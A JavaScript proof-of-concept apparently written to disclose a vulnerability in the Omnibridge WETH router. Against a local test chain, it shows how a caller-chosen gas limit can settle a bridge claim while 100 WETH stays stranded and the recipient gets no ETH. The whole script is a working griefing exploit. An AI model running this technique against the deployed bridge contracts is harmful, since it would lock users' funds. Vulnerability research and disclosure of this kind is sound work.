// PoC 1: permissionless gas-starvation of the Omnibridge receiver callback
// (WETHOmnibridgeRouter path).
//
//   node poc1.js prefix    # code as deployed in ForeignOmnibridge 0x8eB3... / HomeOmnibridge 0x2dbd...
//   node poc1.js current   # this repository (gnosischain/omnibridge @ 009202c)
//
// Local EVM (ganache) + the repository's own contracts and WETHOmnibridgeRouter. No fork, no RPC.
const ganache = require('ganache');
const Web3 = require('web3');
const path = require('path');

const TAG = process.argv[2] || 'prefix';
const arts = require(path.join(__dirname, `artifacts-${TAG}.json`)); // built by compile.js

const provider = ganache.provider({
  logging: { quiet: true },
  wallet: { totalAccounts: 10, defaultBalance: 100000 },
  miner: { blockGasLimit: 30000000 },
  chain: { hardfork: 'istanbul', allowUnlimitedContractSize: true },
});
const web3 = new Web3(provider);
const rpc = (m, p = []) =>
  new Promise((res, rej) =>
    provider.send({ jsonrpc: '2.0', id: Math.floor(Math.random() * 1e6), method: m, params: p }, (e, r) =>
      e ? rej(e) : r.error ? rej(new Error(r.error.message)) : res(r.result)
    )
  );
const E = (n) => web3.utils.toWei(String(n), 'ether');
const W = (v) => web3.utils.fromWei(String(v), 'ether');

let arts_, accounts;
async function deploy(name, args = [], opts = {}) {
  const a = arts_[name];
  if (!a || a.bytecode === '0x') throw new Error('missing artifact ' + name);
  const c = new web3.eth.Contract(a.abi);
  const inst = await c
    .deploy({ data: a.bytecode, arguments: args })
    .send({ from: opts.from || accounts[0], gas: opts.gas || 12000000, value: opts.value || 0 });
  return new web3.eth.Contract(a.abi, inst.options.address);
}

async function main() {
  arts_ = arts;
  accounts = await web3.eth.getAccounts();
  const [owner, user, otherSideUser, attacker, , homeMediator] = accounts;
  const recipient = web3.eth.accounts.create().address; // fresh EOA: 0 ETH, 0 WETH

  // ---- deployment, same order as deploy/src/omnibridge/foreign.js + initializeForeign.js ----
  const weth = await deploy('WETH');
  const amb = await deploy('MockAMB', [4000000]);
  const impl = await deploy('ForeignOmnibridge', [' from xDai']);
  const proxy = await deploy('EternalStorageProxy');
  await proxy.methods.upgradeTo(1, impl.options.address).send({ from: owner });
  const factory = await deploy('TokenFactory', [owner, weth.options.address]);
  const mediator = new web3.eth.Contract(arts.ForeignOmnibridge.abi, proxy.options.address);
  await mediator.methods
    .initialize(
      amb.options.address,
      homeMediator,
      [E(1e6), E(1e5), '1'], // dailyLimit, maxPerTx, minPerTx (defaults, address(0))
      [E(1e6), E(1e5)], // executionDailyLimit, executionMaxPerTx
      2000000, // requestGasLimit
      owner,
      factory.options.address
    )
    .send({ from: owner, gas: 3000000 });
  const router = await deploy('WETHOmnibridgeRouter', [proxy.options.address, weth.options.address, owner]);

  console.log(`build: ${TAG}  ForeignOmnibridge runtime keccak = ${web3.utils.keccak256(arts.ForeignOmnibridge.deployedBytecode).slice(0, 18)}`);

  // ---- a user locks 100 WETH in the mediator (Ethereum -> Gnosis) ----
  await weth.methods.deposit().send({ from: user, value: E(100), gas: 200000 });
  await weth.methods.approve(proxy.options.address, E(100)).send({ from: user });
  await mediator.methods['relayTokens(address,address,uint256)'](weth.options.address, otherSideUser, E(100)).send({ from: user, gas: 1000000 });
  console.log(`mediatorBalance(WETH) = ${W(await mediator.methods.mediatorBalance(weth.options.address).call())} WETH (locked on the mediator)\n`);

  // ---- the claim the user is entitled to: Gnosis -> Ethereum, unwrapped to ETH ----
  const claim = mediator.methods['handleNativeTokensAndCall(address,address,uint256,bytes)'](
    weth.options.address,
    router.options.address,
    E(100),
    recipient
  ).encodeABI();

  const balances = async () => ({
    router: W(await weth.methods.balanceOf(router.options.address).call()),
    mediator: W(await weth.methods.balanceOf(proxy.options.address).call()),
    recipientEth: W(await web3.eth.getBalance(recipient)),
  });

  // ================= 1) caller chooses the gas: safeExecuteSignaturesWithGasLimit =================
  console.log('== 1) safeExecuteSignaturesWithGasLimit(envelope, sigs, G), attacker = accounts[3] ==');
  console.log('      G     tx       router(WETH) mediator(WETH) recipient(ETH)  outcome');
  const rows = [];
  for (let G = 60000; G <= 400000; G += 5000) {
    const snap = await rpc('evm_snapshot');
    const msgId = '0x' + (0xa0000000 + G).toString(16).padStart(64, '0');
    const env = await amb.methods.envelope(msgId, homeMediator, proxy.options.address, G, claim).call();
    let tx = 'ok';
    try {
      await amb.methods.safeExecuteSignaturesWithGasLimit(env, '0x', G).send({
        from: attacker,
        gas: 3000000,
        gasPrice: '2000000000',
      });
    } catch (err) {
      tx = 'revert';
    }
    const b = await balances();
    let outcome;
    if (tx === 'revert') outcome = 'reverts (safe* variant undoes everything)';
    else if (b.router !== '0' && b.recipientEth === '0') outcome = 'GRIEF: WETH stranded in router, message burnt';
    else if (b.recipientEth !== '0' && b.router === '0') outcome = 'delivered';
    else outcome = 'no-op';
    rows.push({ G, tx, ...b, outcome });
    console.log(
      `  ${String(G).padEnd(7)}${tx.padEnd(9)}${b.router.padEnd(11)}${b.mediator.padEnd(13)}${b.recipientEth.padEnd(15)}${outcome}`
    );
    await rpc('evm_revert', [snap]);
  }
  const pristine = await balances();
  console.log(`  (state restored between attempts: router=${pristine.router} mediator=${pristine.mediator} recipient=${pristine.recipientEth})\n`);
  const grief = rows.filter((r) => r.outcome.startsWith('GRIEF'));

  // ================= 2) header gas limit: plain executeSignatures =================
  console.log('== 2) executeSignatures(envelope, sigs) with the gas limit taken from the message header ==');
  const headerGas = grief.length ? grief[0].G : 120000;
  const msgId = '0x' + 'beef'.padStart(64, '0');
  const env = await amb.methods.envelope(msgId, homeMediator, proxy.options.address, headerGas, claim).call();
  let tx2 = 'ok';
  try {
    await amb.methods.executeSignatures(env, '0x').send({ from: attacker, gas: 3000000, gasPrice: '2000000000' });
  } catch (e) {
    tx2 = 'revert';
  }
  const b2 = await balances();
  const status = await amb.methods.messageCallStatus(msgId).call();
  const failedRecv = await amb.methods.failedMessageReceiver(msgId).call();
  console.log(`   headerGas=${headerGas} tx=${tx2} relayedMessages=${await amb.methods.relayedMessages(msgId).call()} messageCallStatus=${status}`);
  console.log(`   failedMessageReceiver=${failedRecv} router=${b2.router} WETH mediator=${b2.mediator} WETH recipient=${b2.recipientEth} ETH`);
  if (b2.router !== '0' || status === false) {
    try {
      await mediator.methods.requestFailedMessageFix(msgId).send({ from: attacker, gas: 1000000 });
      console.log('   requestFailedMessageFix(msgId): accepted -> home side will return the tokens to the sender');
    } catch (e) {
      console.log('   requestFailedMessageFix(msgId): REVERTED -> no rollback path for this message');
    }
  }

  console.log(
    `\nRESULT[${TAG}]: ${
      grief.length
        ? `VULNERABLE - ${grief.length} gas values in [${grief[0].G}, ${grief[grief.length - 1].G}] settle the claim with 100 WETH stranded in the router and 0 ETH delivered`
        : 'no grief window: the mediator reverts whenever the callback cannot finish'
    }`
  );
}

main().then(() => process.exit(0)).catch((e) => {
  console.error(e);
  process.exit(1);
});
